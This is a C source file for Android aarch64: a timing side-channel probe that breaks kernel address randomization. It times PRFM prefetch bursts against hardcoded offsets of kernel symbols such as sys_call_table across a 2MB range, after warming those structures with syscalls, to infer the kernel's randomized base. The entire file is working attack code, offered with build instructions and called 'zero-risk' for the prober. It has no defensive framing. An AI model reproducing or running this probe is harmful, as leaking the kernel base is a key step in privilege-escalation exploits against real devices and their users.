#define _GNU_SOURCE 1
/* slide_probe_d.c — zero-risk check of a sub-2MB image displacement.
 * For every d in [0, 2MB) step 4KB, warm the kernel with a getpid (reads
 * sys_call_table) and a boot_id read (reads random_table), then time a
 * 64-PRFM burst on the page each anchor would occupy at LINK + d + off.
 * A TLB-resident translation costs ~5 ticks; a walk costs ~14-22.
 * PRFM cannot fault. Read-only.
 * Build: aarch64-linux-android33-clang -O2 -static -o slide_probe_d ...
 */
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <sched.h>
#include <sys/syscall.h>

#define LINK 0xffffff8008080000ULL
#define SCT  0x1980758ULL
#define RT   0x2c4d890ULL
#define JF   0x2b87180ULL
#define BID  0x326acecULL

static inline uint64_t cntvct(void)
{
    uint64_t t;
    asm volatile("isb\nmrs %0, cntvct_el0" : "=r"(t));
    return t;
}

static uint64_t burst(uint64_t va)
{
    uint64_t t0 = cntvct();
    for (int i = 0; i < 64; i++)
        asm volatile("prfm pldl1keep, [%0]" :: "r"(va) : "memory");
    return cntvct() - t0;
}

int main(int argc, char **argv)
{
    int cpu = argc > 1 ? atoi(argv[1]) : 0;
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    (void)sched_setaffinity(0, sizeof(set), &set);
    int bid = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    printf("probe_d cpu=%d\n", cpu);
    for (uint64_t d = 0; d < 0x200000ULL; d += 0x1000ULL) {
        char b[8];
        (void)syscall(SYS_getpid);
        if (bid >= 0)
            (void)pread(bid, b, sizeof(b), 0);
        uint64_t sct = burst(LINK + d + SCT);
        uint64_t rt  = burst(LINK + d + RT);
        uint64_t jf  = burst(LINK + d + JF);
        printf("T %05llx %llu %llu %llu\n",
               (unsigned long long)d, (unsigned long long)sct,
               (unsigned long long)rt, (unsigned long long)jf);
        fflush(stdout);
    }
    if (bid >= 0)
        close(bid);
    printf("done\n");
    return 0;
}
